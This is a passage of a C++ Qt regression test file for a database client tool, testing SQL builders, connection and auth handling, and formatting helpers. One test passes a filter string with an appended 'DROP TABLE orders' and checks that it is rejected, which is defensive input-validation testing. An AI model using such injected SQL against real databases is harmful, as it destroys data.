        oFk.name = QStringLiteral("fk_orders_users");
        oFk.columns = {QStringLiteral("user_id")};
        oFk.referenceTable = QStringLiteral("users");
        oFk.referenceColumns = {QStringLiteral("id")};
        orders.objects << oFk;

        quesail::TableDefinition refunds;
        refunds.node.object = QStringLiteral("refunds");
        quesail::TableObject rFk;
        rFk.kind = quesail::TableObjectKind::ForeignKey;
        rFk.name = QStringLiteral("fk_refunds_orders");
        rFk.columns = {QStringLiteral("order_id")};
        rFk.referenceTable = QStringLiteral("orders");
        rFk.referenceColumns = {QStringLiteral("id")};
        refunds.objects << rFk;

        const auto rels = quesail::collectBidirectionalTableRelations({users, orders, refunds}, QStringLiteral("orders"));
        QCOMPARE(rels.size(), 2);
        QVERIFY(rels.at(0).outgoing);
        QCOMPARE(rels.at(0).targetTable, QStringLiteral("users"));
        QVERIFY(!rels.at(1).outgoing);
        QCOMPARE(rels.at(1).sourceTable, QStringLiteral("refunds"));
    }

    // AK8: View ORDER BY top-level detection
    {
        QVERIFY(quesail::viewDefinitionHasTopLevelOrderBy(
            QStringLiteral("CREATE VIEW v_recent AS SELECT id, created_at FROM logs ORDER BY created_at DESC")));
        QVERIFY(!quesail::viewDefinitionHasTopLevelOrderBy(
            QStringLiteral("CREATE VIEW v_ranked AS SELECT ROW_NUMBER() OVER (ORDER BY id) AS rn FROM logs")));
    }

    // AK9: Stale session reconnect-before-retry classification
    {
        QVERIFY(quesail::requiresSessionReconnectBeforeRetry(
            QStringLiteral("FATAL: terminating connection due to administrator command")));
        QVERIFY(quesail::requiresSessionReconnectBeforeRetry(
            QStringLiteral("ERROR 2006 (HY000): MySQL server has gone away")));
    }

    // AK10: Imported connection credential-source normalizer
    {
        quesail::ConnectionProfile imported;
        imported.driver = quesail::DatabaseKind::PostgreSQL;
        imported.credentialSource = quesail::CredentialSource::Prompt;
        quesail::normalizeImportedConnectionForSecretStorage(imported, true);
        QVERIFY(!imported.id.isEmpty());
        QVERIFY(imported.savePassword);
        QCOMPARE(imported.credentialSource, quesail::CredentialSource::SystemStore);
    }
}

void WorkbenchRegressionTest::testSprintAKBugFixesAndRegressions() {
    // Regression AK5: Embedded semicolon in filter string is rejected
    {
        quesail::CatalogNode node;
        node.object = QStringLiteral("orders");
        QVERIFY(quesail::buildPartitionedTablePreviewSql(
                    quesail::DatabaseKind::PostgreSQL, node, QStringLiteral("1=1; DROP TABLE orders"), 100)
                    .isEmpty());
    }

    // Regression AK6: Deep nesting or unbalanced WKT parens fail safely without recursion
    {
        const QString deepWkt = QString(32, QLatin1Char('(')) + QStringLiteral("0 0") + QString(32, QLatin1Char(')'));
        const auto deepChk = quesail::inspectWktGeometryComplexity(deepWkt, 16, 1000);
        QVERIFY(!deepChk.safe);
        QVERIFY(!deepChk.error.isEmpty());

        QVERIFY(!quesail::inspectWktGeometryComplexity(QStringLiteral("POINT((0 0)")).safe);
    }

    // Regression AK9 & AK10: Permission error doesn't trigger reconnect; SQLite stays Passwordless
    {
        QVERIFY(!quesail::requiresSessionReconnectBeforeRetry(QStringLiteral("ERROR: permission denied for table users")));

        quesail::ConnectionProfile sqlite;
        sqlite.driver = quesail::DatabaseKind::SQLite;
        sqlite.password = QStringLiteral("should_clear");
        quesail::normalizeImportedConnectionForSecretStorage(sqlite, true);
        QVERIFY(sqlite.password.isEmpty());
        QVERIFY(!sqlite.savePassword);
        QCOMPARE(sqlite.credentialSource, quesail::CredentialSource::Passwordless);
    }
}

void WorkbenchRegressionTest::testSprintALFeatures() {
    // AL1: Image BLOB MIME type detection including WebP & AVIF
    {
        QByteArray webp;
        webp.append("RIFF", 4);
        webp.append("\x24\x00\x00\x00", 4);
        webp.append("WEBP", 4);
        QCOMPARE(quesail::detectBlobImageMimeType(webp), QStringLiteral("image/webp"));

        QByteArray avif = QByteArray::fromHex("00000018") + QByteArray("ftypavif");
        QCOMPARE(quesail::detectBlobImageMimeType(avif), QStringLiteral("image/avif"));
    }

    // AL2: Session manager auto-refresh pause guard on disconnect / repeated errors
    {
        QVERIFY(quesail::shouldPauseMonitorAutoRefresh(false, QString(), 0));
        QVERIFY(quesail::shouldPauseMonitorAutoRefresh(true, QStringLiteral("connection is closed"), 1));
        QVERIFY(quesail::shouldPauseMonitorAutoRefresh(true, QStringLiteral("timeout"), 3, 3));
        QVERIFY(!quesail::shouldPauseMonitorAutoRefresh(true, QString(), 0, 3));
    }

    // AL3: Constraint ENABLE/DISABLE DDL generator
    {
        quesail::CatalogNode node;
        node.schema = QStringLiteral("dbo");
        node.object = QStringLiteral("orders");
        QCOMPARE(quesail::buildToggleConstraintSql(
                     quesail::DatabaseKind::SQLServer, node, QStringLiteral("chk_positive"),
                     quesail::TableObjectKind::Check, false),
                 QStringLiteral("ALTER TABLE [dbo].[orders] NOCHECK CONSTRAINT [chk_positive];"));
        QCOMPARE(quesail::buildToggleConstraintSql(
                     quesail::DatabaseKind::MySQL, node, QStringLiteral("chk_positive"),
                     quesail::TableObjectKind::Check, true),
                 QStringLiteral("ALTER TABLE `dbo`.`orders` ALTER CHECK `chk_positive` ENFORCED;"));
        QCOMPARE(quesail::buildToggleConstraintSql(
                     quesail::DatabaseKind::Oracle, node, QStringLiteral("FK_USER"),
                     quesail::TableObjectKind::ForeignKey, false),
                 QStringLiteral("ALTER TABLE \"dbo\".\"orders\" DISABLE CONSTRAINT \"FK_USER\";"));
    }

    // AL4: Long SQL NOTICE wrapping preserves text instead of dropping/blanking
    {
        const QString longNotice = QString(210, QLatin1Char('N'));
        const QStringList lines = quesail::splitAndWrapServerNoticeLines(longNotice, 100, 50);
        QCOMPARE(lines.size(), 3);
        QCOMPARE(lines.join(QString()), longNotice);
    }

    // AL5: Ubuntu / Java PKIX certification path error match
    {
        QVERIFY(quesail::isTlsCertificateTrustError(
            QStringLiteral("PKIX path building failed: unable to find valid certification path to requested target")));
    }

    // AL6: Selection Markdown table formatter preserves column headers and escapes pipes
    {
        const QString md = quesail::formatSelectionAsMarkdownTable(
            {QStringLiteral("id"), QStringLiteral("title")},
            {{QStringLiteral("1"), QStringLiteral("a|b")}},
            true);
        QVERIFY(md.startsWith(QStringLiteral("| id | title |")));
        QVERIFY(md.contains(QStringLiteral("| --- | --- |")));
        QVERIFY(md.contains(QStringLiteral("| 1 | a\\|b |")));
    }

    // AL7: JSON export cell unwrapper turns JSON text into native JSON object/array
    {
        const QJsonValue objVal = quesail::exportJsonCellValue(
            QVariant(QStringLiteral("{\"k\":123}")), QStringLiteral("JSONB"), true);
        QVERIFY(objVal.isObject());
        QCOMPARE(objVal.toObject().value(QStringLiteral("k")).toInt(), 123);
    }

    // AL8: DuckDB / SQLite embedded file idle auto-disconnect defaults
    {
        QCOMPARE(quesail::recommendedIdleDisconnectSeconds(quesail::DatabaseKind::DuckDb), 120);
        QCOMPARE(quesail::recommendedIdleDisconnectSeconds(quesail::DatabaseKind::PostgreSQL), 0);
        QCOMPARE(quesail::recommendedIdleDisconnectSeconds(quesail::DatabaseKind::PostgreSQL, 600), 600);
    }

    // AL9: SSH tunnel loopback normalization
    {
        QCOMPARE(quesail::normalizeSshTunnelTargetHost(QStringLiteral("localhost"), true),
                 QStringLiteral("127.0.0.1"));
        QCOMPARE(quesail::normalizeSshTunnelTargetHost(QStringLiteral("::1"), true),
                 QStringLiteral("127.0.0.1"));
        QCOMPARE(quesail::normalizeSshTunnelTargetHost(QStringLiteral("10.0.0.5"), true),
                 QStringLiteral("10.0.0.5"));
    }

    // AL10: ClickHouse active-parts row count query in buildFastRowCountQuerySql
    {
        quesail::CatalogNode chNode;
        chNode.database = QStringLiteral("logs");
        chNode.object = QStringLiteral("requests");
        const auto ch = quesail::buildFastRowCountQuerySql(quesail::DatabaseKind::ClickHouse, chNode);
        QVERIFY(!ch.approximate);
        QVERIFY(ch.sql.contains(QStringLiteral("system.parts")));
        QVERIFY(ch.sql.contains(QStringLiteral("active = 1")));
    }
}

void WorkbenchRegressionTest::testSprintALBugFixesAndRegressions() {
    // Regression AL1 & AL3: Random bytes return empty MIME; PG disable returns empty (unsupported safely)
    {
        QVERIFY(quesail::detectBlobImageMimeType(QByteArray("plain text")).isEmpty());
        quesail::CatalogNode pg;
        pg.object = QStringLiteral("users");
        QVERIFY(quesail::buildToggleConstraintSql(
                    quesail::DatabaseKind::PostgreSQL, pg, QStringLiteral("chk_age"),
                    quesail::TableObjectKind::Check, false)
                    .isEmpty());
    }

    // Regression AL6 & AL7: Empty markdown selection returns empty; invalid JSON stays string
    {
        QVERIFY(quesail::formatSelectionAsMarkdownTable({}, {}).isEmpty());
        const QJsonValue broken = quesail::exportJsonCellValue(
            QVariant(QStringLiteral("{not json")), QStringLiteral("JSON"), true);
        QVERIFY(broken.isString());
        QCOMPARE(broken.toString(), QStringLiteral("{not json"));
    }
}

void WorkbenchRegressionTest::testSprintAMFeatures() {
    // AM1: Oracle RAW(16) GUID formatting (standard big-endian vs mixed-endian)
    {
        const QByteArray raw = QByteArray::fromHex("00112233445566778899AABBCCDDEEFF");
        const auto stdGuid = quesail::formatRaw16AsGuid(raw, quesail::RawGuidByteOrder::StandardBigEndian, false);
        QVERIFY(stdGuid.has_value());
        QCOMPARE(*stdGuid, QStringLiteral("00112233-4455-6677-8899-aabbccddeeff"));

        const auto dotNetGuid = quesail::formatRaw16AsGuid(raw, quesail::RawGuidByteOrder::DotNetMixedEndian, true);
        QVERIFY(dotNetGuid.has_value());
        QCOMPARE(*dotNetGuid, QStringLiteral("33221100-5544-7766-8899-AABBCCDDEEFF"));
    }

    // AM2: Azure SQL username normalization & Error 40532 detection
    {
        QCOMPARE(quesail::normalizeAzureSqlLoginUser(
                     QStringLiteral("myorg.database.windows.net"), QStringLiteral("dbadmin")),
                 QStringLiteral("dbadmin@myorg"));
        QCOMPARE(quesail::normalizeAzureSqlLoginUser(
                     QStringLiteral("myorg.database.windows.net"), QStringLiteral("dbadmin@myorg")),
                 QStringLiteral("dbadmin@myorg"));
        QVERIFY(quesail::isAzureSqlServerNameMismatchError(
            QStringLiteral("Msg 40532, Level 20: Cannot open server \"database.windows.net\" requested by the login.")));
    }

    // AM3: Partitioned table child grouping classifier
    {
        const QStringList allTables{
            QStringLiteral("events"),
            QStringLiteral("events_2026_01"),
            QStringLiteral("events_default"),
            QStringLiteral("user_p1"), // standalone table (no "user" parent!)
            QStringLiteral("users")
        };
        const auto grouped = quesail::groupPartitionedTables(allTables);
        QVERIFY(grouped.topLevelTables.contains(QStringLiteral("events")));
        QVERIFY(grouped.topLevelTables.contains(QStringLiteral("user_p1")));
        QVERIFY(grouped.topLevelTables.contains(QStringLiteral("users")));
        QCOMPARE(grouped.partitionsByParent.value(QStringLiteral("events")),
                 (QStringList{QStringLiteral("events_2026_01"), QStringLiteral("events_default")}));
    }

    // AM4: Content-hash exact dirty-state tracking
    {
        const QString orig = QStringLiteral("SELECT 1;\n");
        const QByteArray baseline = quesail::computeScriptContentHash(orig);
        QVERIFY(!quesail::isScriptContentModified(baseline, orig));
        QVERIFY(quesail::isScriptContentModified(baseline, QStringLiteral("SELECT 2;\n")));
        QVERIFY(!quesail::isScriptContentModified(baseline, orig));
    }

    // AM5: JSON colon-path vs SQL named bind parameter extraction
    {
        const QString snowflakeSql = QStringLiteral(
            "SELECT try_parse_json(payload):user:id, val::varchar FROM t "
            "WHERE tenant_id = :tenantId AND region = :regionName AND tag = ':ignored'");
        const QStringList params = quesail::extractNamedBindParameters(quesail::DatabaseKind::Snowflake, snowflakeSql);
        QCOMPARE(params, (QStringList{QStringLiteral("tenantId"), QStringLiteral("regionName")}));
    }

    // AM6: Multi-encoding text export converter
    {
        const QByteArray bomUtf8 = quesail::encodeExportText(QStringLiteral("id,name"), QStringLiteral("UTF-8-BOM"));
        QVERIFY(bomUtf8.startsWith(QByteArray::fromHex("EFBBBF")));
        QCOMPARE(bomUtf8.mid(3), QByteArray("id,name"));

        const QByteArray u16le = quesail::encodeExportText(QStringLiteral("AB"), QStringLiteral("UTF-16LE"), true);
        QCOMPARE(u16le, QByteArray::fromHex("FFFE41004200"));
    }

    // AM7: Redis Cluster loopback NAT host remap & ElastiCache safe SCAN command
    {
        QCOMPARE(quesail::remapRedisClusterRedirectHost(
                     QStringLiteral("127.0.0.1"), QStringLiteral("cache.prod.internal")),
                 QStringLiteral("cache.prod.internal"));
        QCOMPARE(quesail::remapRedisClusterRedirectHost(
                     QStringLiteral("10.0.1.9"), QStringLiteral("cache.prod.internal")),
                 QStringLiteral("10.0.1.9"));

        const QStringList scanCmd = quesail::buildRedisSafeScanCommand(
            QByteArrayLiteral("42"), QStringLiteral("session:*"), 300);
        QCOMPARE(scanCmd, (QStringList{QStringLiteral("SCAN"), QStringLiteral("42"),
                                       QStringLiteral("MATCH"), QStringLiteral("session:*"),
                                       QStringLiteral("COUNT"), QStringLiteral("300")}));
    }

    // AM8: Result column header deduplication preserving __ underscores
    {
        const QStringList raw{
            QStringLiteral("a__b__c"), QStringLiteral("id"), QStringLiteral("ID"), QString()
        };
        QCOMPARE(quesail::deduplicateResultColumnNames(raw),
                 (QStringList{QStringLiteral("a__b__c"), QStringLiteral("id"),
                              QStringLiteral("ID (2)"), QStringLiteral("column_4")}));
    }

    // AM9: Windows NTLM DOMAIN\\user & UPN splitting + untrusted domain error detection
    {
        const auto domUser = quesail::splitWindowsDomainUser(QStringLiteral("CORP\\alice"));
        QCOMPARE(domUser.domain, QStringLiteral("CORP"));
        QCOMPARE(domUser.username, QStringLiteral("alice"));

        const auto upnUser = quesail::splitWindowsDomainUser(QStringLiteral("alice@corp.local"));
        QCOMPARE(upnUser.domain, QStringLiteral("corp.local"));
        QCOMPARE(upnUser.username, QStringLiteral("alice"));

        QVERIFY(quesail::isSqlServerUntrustedDomainError(
            QStringLiteral("Login failed. The login is from an untrusted domain and cannot be used with Integrated authentication.")));
    }

    // AM10: Column sort default toggle & bounded spatial cell preview
    {
        QCOMPARE(quesail::ui::nextGridColumnSortOrder(-1, Qt::AscendingOrder, 2, Qt::DescendingOrder),
                 Qt::DescendingOrder);
        QCOMPARE(quesail::ui::nextGridColumnSortOrder(2, Qt::DescendingOrder, 2, Qt::DescendingOrder),
                 Qt::AscendingOrder);

        const QString giantWkt = QStringLiteral("MULTIPOLYGON(((") + QString(300, QLatin1Char('1')) + QStringLiteral(")))");
        const QString preview = quesail::formatBoundedSpatialCellPreview(giantWkt, 40);
        QVERIFY(preview.contains(QStringLiteral("... (")));
        QVERIFY(preview.size() < giantWkt.size());
    }
}

void WorkbenchRegressionTest::testSprintAMBugFixesAndRegressions() {
    // Regression AM1 & AM2: Wrong RAW size returns nullopt; non-Azure host unchanged
    {
        QVERIFY(!quesail::formatRaw16AsGuid(QByteArray::fromHex("AABB")).has_value());
        QCOMPARE(quesail::normalizeAzureSqlLoginUser(QStringLiteral("10.0.0.5"), QStringLiteral("sa")),
                 QStringLiteral("sa"));
    }

    // Regression AM4 & AM5: Empty baseline & MySQL := assignment never confuse bind params
    {
        QVERIFY(!quesail::isScriptContentModified(QByteArray(), QString()));
        QVERIFY(quesail::isScriptContentModified(QByteArray(), QStringLiteral("SELECT 1")));
        QVERIFY(quesail::extractNamedBindParameters(
                    quesail::DatabaseKind::MySQL, QStringLiteral("SET @x := 1; SELECT @x;"))
                    .isEmpty());
    }

    // Regression AM7 & AM9: Bounds enforced on SCAN COUNT; empty domain user stays empty
    {
        const QStringList minScan = quesail::buildRedisSafeScanCommand(QByteArray(), QString(), 1);
        QCOMPARE(minScan.last(), QStringLiteral("10"));
        const auto emptyWin = quesail::splitWindowsDomainUser(QStringLiteral("   "));
        QVERIFY(emptyWin.domain.isEmpty());
        QVERIFY(emptyWin.username.isEmpty());
    }
}

void WorkbenchRegressionTest::testSprintANFeatures() {
    // AN1: Long ENUM/SET allowed-values parser & bounded type preview
    {
        const QString enumType = QStringLiteral("ENUM('pending','paid','shipped','cancelled','refunded','disputed')");
        QCOMPARE(quesail::parseEnumOrSetColumnValues(enumType).size(), 6);
        const QString preview = quesail::formatBoundedEnumTypePreview(enumType, 3, 120);
        QVERIFY(preview.contains(QStringLiteral("+3 more")));
    }

    // AN2: Post-import PostgreSQL sequence resync SQL
    {
        const QString resyncSql = quesail::buildPostgresPostImportSequenceResyncSql(
            QStringLiteral("billing"), QStringLiteral("invoices"), QStringLiteral("id"));
        QVERIFY(resyncSql.contains(QStringLiteral("pg_get_serial_sequence('\"billing\".\"invoices\"', 'id')")));
        QVERIFY(resyncSql.contains(QStringLiteral("MAX(\"id\")")));
    }

    // AN3: Export/import cell value transformer
    {
        QCOMPARE(quesail::applyExportCellTransform(
                     QStringLiteral("alice@example.com"),
                     {quesail::CellTransformKind::MaskEmail, {}, {}}),
                 QStringLiteral("a***@example.com"));
        QCOMPARE(quesail::applyExportCellTransform(
                     QStringLiteral("  hello "),
                     {quesail::CellTransformKind::Trim, {}, {}}),
                 QStringLiteral("hello"));
    }

    // AN4: Db2 z/OS non-retryable security service diagnostic
    {
        const auto hint = quesail::diagnoseDb2SecurityServiceError(
            QStringLiteral("SQLCODE=-4214: Connection authorization failure: local security service non-retryable error"));
        QVERIFY(hint.nonRetryable);
        QVERIFY(!hint.suggestedSecurityMechanism.isEmpty());
        QVERIFY(!hint.remediation.isEmpty());
    }

    // AN5: Structured JSON pretty preview & serialized array parser
    {
        bool truncated = false;
        const QString jsonPreview = quesail::formatInlineJsonPreview(QStringLiteral("{\"a\":1,\"b\":[2,3]}"), 4096, &truncated);
        QVERIFY(!truncated);
        QVERIFY(jsonPreview.contains(QLatin1Char('\n')));
        QVERIFY(jsonPreview.contains(QStringLiteral("\"a\": 1")));

        const auto pgArr = quesail::parseSerializedArrayPreview(QStringLiteral("{alpha,\"beta,gamma\",NULL}"));
        QVERIFY(pgArr.has_value());
        QCOMPARE(*pgArr, (QStringList{QStringLiteral("alpha"), QStringLiteral("beta,gamma"), QStringLiteral("NULL")}));

        const auto phpArr = quesail::parseSerializedArrayPreview(
            QStringLiteral("a:2:{i:0;s:3:\"foo\";i:1;i:42;}"));
        QVERIFY(phpArr.has_value());
        QCOMPARE(*phpArr, (QStringList{QStringLiteral("foo"), QStringLiteral("42")}));
    }

    // AN6: Query split orientation persistence
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString cfgPath = dir.filePath(QStringLiteral("settings.json"));
        ApplicationSettings saved;
        saved.querySplitLayout = QStringLiteral("horizontal");
        saveApplicationSettings(cfgPath, saved);
        const ApplicationSettings loaded = loadApplicationSettings(cfgPath);
        QCOMPARE(loaded.querySplitLayout, QStringLiteral("horizontal"));
    }

    // AN7: SQL Server integrated pass-through auth detection
    {
        quesail::ConnectionProfile mssql;
        mssql.driver = quesail::DatabaseKind::SQLServer;
        mssql.advanced.sqlServerAuthMode = quesail::SqlServerAuthMode::WindowsIntegrated;
        QString hint;
        QVERIFY(quesail::allowsPasswordlessIntegratedAuth(mssql, &hint));
        QVERIFY(!hint.isEmpty());
    }

    // AN8: Row edit suggestions ranking prefix matches ahead of substring matches
    {
        const QStringList suggestions = quesail::buildRowEditSuggestions(
            QStringLiteral("ENUM('open','closed','reopen')"),
            {QStringLiteral("open"), QStringLiteral("pending_open")},
            QStringLiteral("op"),
            10);
        QVERIFY(!suggestions.isEmpty());
        QCOMPARE(suggestions.at(0), QStringLiteral("open"));
        QVERIFY(suggestions.contains(QStringLiteral("reopen")));
    }

    // AN9: Recent script files LRU & filter
    {
        QStringList recent = quesail::updateRecentScriptFiles(
            {QStringLiteral("/sql/init.sql"), QStringLiteral("/sql/report.sql")},
            QStringLiteral("/sql/report.sql"),
            10);
        QCOMPARE(recent.at(0), QStringLiteral("/sql/report.sql"));
        QCOMPARE(recent.size(), 2);
        QCOMPARE(quesail::filterRecentScriptFiles(recent, QStringLiteral("rep")),
                 QStringList{QStringLiteral("/sql/report.sql")});
    }

    // AN10: Closable query tab policy & step column reorder
    {
        QVERIFY(quesail::ui::canCloseWorkspaceTabAt(0, 1, true));
        QVERIFY(!quesail::ui::canCloseWorkspaceTabAt(0, 1, false));

        quesail::TableColumn c1, c2, c3;
        c1.name = QStringLiteral("id");
        c2.name = QStringLiteral("name");
        c3.name = QStringLiteral("email");
        QVector<quesail::TableColumn> cols{c1, c2, c3};
        QVERIFY(quesail::moveTableColumnByOffset(cols, 2, -1));
        QCOMPARE(cols.at(1).name, QStringLiteral("email"));
        QCOMPARE(cols.at(2).name, QStringLiteral("name"));
    }
}

void WorkbenchRegressionTest::testSprintANBugFixesAndRegressions() {
    // Regression AN1 & AN2: Non-enum types & empty table return safely
    {
        QVERIFY(quesail::parseEnumOrSetColumnValues(QStringLiteral("VARCHAR(64)")).isEmpty());
        QVERIFY(quesail::buildPostgresPostImportSequenceResyncSql(QStringLiteral("public"), QString(), QStringLiteral("id")).isEmpty());
    }

    // Regression AN4 & AN5: Unrecognized error & invalid JSON/array return empty/nullopt
    {
        QVERIFY(!quesail::diagnoseDb2SecurityServiceError(QStringLiteral("Timeout expired")).nonRetryable);
        QVERIFY(quesail::formatInlineJsonPreview(QStringLiteral("plain text")).isEmpty());
        QVERIFY(!quesail::parseSerializedArrayPreview(QStringLiteral("hello world")).has_value());
    }

    // Regression AN7 & AN10: Non-MSSQL auth returns false; out-of-bounds reorder returns false
    {
        quesail::ConnectionProfile pg;
        pg.driver = quesail::DatabaseKind::PostgreSQL;
        QVERIFY(!quesail::allowsPasswordlessIntegratedAuth(pg));

        QVector<quesail::TableColumn> cols;
        QVERIFY(!quesail::moveTableColumnByOffset(cols, 0, 1));
        QVERIFY(!quesail::ui::canCloseWorkspaceTabAt(2, 2, true));
    }
}

void WorkbenchRegressionTest::testSprintAOFeatures() {
    // AO1: MySQL mysql_clear_password TLS/SSH transport guard
    {
        quesail::ConnectionProfile tlsMysql;
        tlsMysql.driver = quesail::DatabaseKind::MySQL;
        tlsMysql.tls = true;
        QVERIFY(quesail::validateMysqlCleartextAuth(tlsMysql, true).allowed);

        quesail::ConnectionProfile sshMysql;
        sshMysql.driver = quesail::DatabaseKind::MySQL;
        sshMysql.tls = false;
        sshMysql.ssh.enabled = true;
        QVERIFY(quesail::validateMysqlCleartextAuth(sshMysql, true).allowed);
    }

    // AO2: Exact 64-bit integer display formatting (avoids 53-bit float rounding)
    {
        const qint64 snowflakeId = 9007199254740993LL;
        QCOMPARE(quesail::formatExactGridIntegerOrDecimal(QVariant(snowflakeId)),
                 QStringLiteral("9007199254740993"));
        QCOMPARE(quesail::formatExactGridIntegerOrDecimal(QVariant(static_cast<quint64>(18446744073709551615ULL))),
                 QStringLiteral("18446744073709551615"));
    }

    // AO3: MySQL SHOW INDEX Non_unique flag interpretation (0 => UNIQUE)
    {
        QVERIFY(quesail::isMysqlIndexUniqueFromNonUniqueFlag(QVariant(0)));
        QVERIFY(quesail::isMysqlIndexUniqueFromNonUniqueFlag(QVariant(QStringLiteral("0"))));
        QVERIFY(!quesail::isMysqlIndexUniqueFromNonUniqueFlag(QVariant(1)));
        QVERIFY(!quesail::isMysqlIndexUniqueFromNonUniqueFlag(QVariant(QStringLiteral("1"))));
    }

    // AO4: Index DDL honoring Unqualified / SchemaOnly / Full qualification mode
    {
        quesail::CatalogNode node;
        node.database = QStringLiteral("app_db");
        node.schema = QStringLiteral("public");
        node.object = QStringLiteral("users");
        QCOMPARE(quesail::buildCreateIndexDdl(
                     quesail::DatabaseKind::PostgreSQL, node, QStringLiteral("idx_users_email"),
                     {QStringLiteral("lower(email)")}, true, quesail::DdlQualificationMode::Unqualified),
                 QStringLiteral("CREATE UNIQUE INDEX \"idx_users_email\" ON \"users\" (lower(email));"));
        QCOMPARE(quesail::buildCreateIndexDdl(
                     quesail::DatabaseKind::PostgreSQL, node, QStringLiteral("idx_users_id"),
                     {QStringLiteral("id desc")}, false, quesail::DdlQualificationMode::SchemaOnly),
                 QStringLiteral("CREATE INDEX \"idx_users_id\" ON \"public\".\"users\" (\"id\" DESC);"));
    }

    // AO5: Multi-result empty tab filter & auto-show server output panel policy
    {
        quesail::QueryResult emptyDdl;
        QVERIFY(!quesail::shouldOpenResultGridTab(emptyDdl, false));
        quesail::QueryResult tabular;
        tabular.columns << QStringLiteral("id");
        QVERIFY(quesail::shouldOpenResultGridTab(tabular, false));

        QVERIFY(quesail::shouldAutoShowServerOutputPanel({QStringLiteral("NOTICE: row count = 4")}, false));
        QVERIFY(!quesail::shouldAutoShowServerOutputPanel({QStringLiteral("NOTICE: x")}, true));
    }

    // AO6: Multi-value FK navigation IN predicate
    {
        QCOMPARE(quesail::buildMultiValueFkInPredicate(
                     QStringLiteral("tag_id"), {QStringLiteral("10"), QStringLiteral("20"), QStringLiteral("10")},
                     quesail::DatabaseKind::PostgreSQL, true),
                 QStringLiteral("\"tag_id\" IN (10, 20)"));
        QCOMPARE(quesail::buildMultiValueFkInPredicate(
                     QStringLiteral("tag_id"), {QStringLiteral("only_one")},
                     quesail::DatabaseKind::MySQL, false),
                 QStringLiteral("`tag_id` = 'only_one'"));
    }

    // AO7: Navigator filter auto-expand safety budget
    {
        const auto small = quesail::evaluateNavigatorFilterAutoExpand(QStringLiteral("order"), 18, 250);
        QVERIFY(small.shouldAutoExpand);
        QCOMPARE(small.maxNodesToExpand, 18);

        const auto huge = quesail::evaluateNavigatorFilterAutoExpand(QStringLiteral("a"), 5000, 250);
        QVERIFY(!huge.shouldAutoExpand);
        QCOMPARE(huge.maxNodesToExpand, 250);
    }

    // AO8: DuckDB session working directory SQL
    {
        QCOMPARE(quesail::buildDuckDbSearchPathSql(QStringLiteral("/data/lake's/csv")),
                 QStringLiteral("SET file_search_path = '/data/lake''s/csv';"));
    }

    // AO9: Redis TLS SNI & ElastiCache detection
    {
        const auto aws = quesail::resolveRedisTlsEndpoint(
            QStringLiteral("clustercfg.prod.abc123.use1.cache.amazonaws.com"), false);
        QVERIFY(aws.useTls);
        QVERIFY(aws.requiresServerNameIndication);
        QCOMPARE(aws.sniHost, QStringLiteral("clustercfg.prod.abc123.use1.cache.amazonaws.com"));
    }

    // AO10: SSH-tunneled dump/restore CLI endpoint resolver
    {
        quesail::ConnectionProfile prof;
        prof.host = QStringLiteral("10.0.2.55");
        prof.port = 3306;
        prof.ssh.enabled = true;
        const auto ep = quesail::resolveDumpRestoreEndpoint(prof, QStringLiteral("localhost"), 49152);
        QVERIFY(ep.viaTunnel);
        QCOMPARE(ep.host, QStringLiteral("127.0.0.1"));
        QCOMPARE(ep.port, 49152);
    }
}

void WorkbenchRegressionTest::testSprintAOBugFixesAndRegressions() {
    // Regression AO1: Plaintext MySQL cleartext auth rejected without TLS/SSH
    {
        quesail::ConnectionProfile insecure;
        insecure.driver = quesail::DatabaseKind::MySQL;
        insecure.tls = false;
        insecure.ssh.enabled = false;
        const auto chk = quesail::validateMysqlCleartextAuth(insecure, true);
        QVERIFY(!chk.allowed);
        QVERIFY(!chk.warning.isEmpty());
    }

    // Regression AO2 & AO3: Null variants format cleanly and return non-unique safely
    {
        QVERIFY(quesail::formatExactGridIntegerOrDecimal(QVariant()).isEmpty());
        QVERIFY(!quesail::isMysqlIndexUniqueFromNonUniqueFlag(QVariant()));
    }

    // Regression AO7, AO8, AO9: Empty queries, control chars & bare IP without SNI override stay safe
    {
        QVERIFY(!quesail::evaluateNavigatorFilterAutoExpand(QStringLiteral("  "), 5).shouldAutoExpand);
        QVERIFY(quesail::buildDuckDbSearchPathSql(QStringLiteral("/tmp/bad\npath")).isEmpty());
        const auto ipRedis = quesail::resolveRedisTlsEndpoint(QStringLiteral("127.0.0.1"), true);
        QVERIFY(ipRedis.sniHost.isEmpty());
    }
}

void WorkbenchRegressionTest::testSprintAPFeatures() {
    // AP1: Data editor SQL expression literal formatter
    {
        QCOMPARE(quesail::formatDataEditCellRhsSql(
                     quesail::DatabaseKind::MySQL, {QStringLiteral("NOW()"), true}),
                 QStringLiteral("NOW()"));
        QCOMPARE(quesail::formatDataEditCellRhsSql(
                     quesail::DatabaseKind::MySQL, {QStringLiteral("O'Reilly"), false}),
                 QStringLiteral("'O''Reilly'"));
        QCOMPARE(quesail::formatDataEditCellRhsSql(
                     quesail::DatabaseKind::PostgreSQL, {QVariant(), false}),
                 QStringLiteral("NULL"));
    }

    // AP2: Oracle CASE WHEN functional index preservation
    {
        const QString expr = QStringLiteral("CASE WHEN status = 'ACTIVE' THEN user_id ELSE NULL END");
        QVERIFY(quesail::isFunctionalIndexExpression(expr));
        QCOMPARE(quesail::formatIndexKeyItem(quesail::DatabaseKind::Oracle, expr), expr);
    }

    // AP3: ClickHouse Map(K, V) ordered key-value preview
    {
        const QString rendered = quesail::formatClickHouseMapPreview({
            {QStringLiteral("env"), QStringLiteral("prod")},
            {QStringLiteral("tier"), QStringLiteral("web's")}
        });
        QCOMPARE(rendered, QStringLiteral("{'env':'prod', 'tier':'web\\'s'}"));
    }

    // AP4: SQL INSERT skipping NULL columns
    {
        const QString sql = quesail::buildSqlInsertRowSkippingNulls(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("\"public\".\"users\""),
            {QStringLiteral("id"), QStringLiteral("nickname"), QStringLiteral("email")},
            {42, QVariant(), QStringLiteral("a@b.com")},
            true);
        QCOMPARE(sql, QStringLiteral("INSERT INTO \"public\".\"users\" (\"id\", \"email\") VALUES (42, E'a@b.com');"));
    }

    // AP5: Table partition data preview SQL
    {
        quesail::CatalogNode node;
        node.schema = QStringLiteral("logs");
        node.object = QStringLiteral("events");
        QCOMPARE(quesail::buildTablePartitionDataQuerySql(
                     quesail::DatabaseKind::MySQL, node, QStringLiteral("p2026_12"), 50),
                 QStringLiteral("SELECT * FROM `logs`.`events` PARTITION (`p2026_12`) LIMIT 50"));
        QCOMPARE(quesail::buildTablePartitionDataQuerySql(
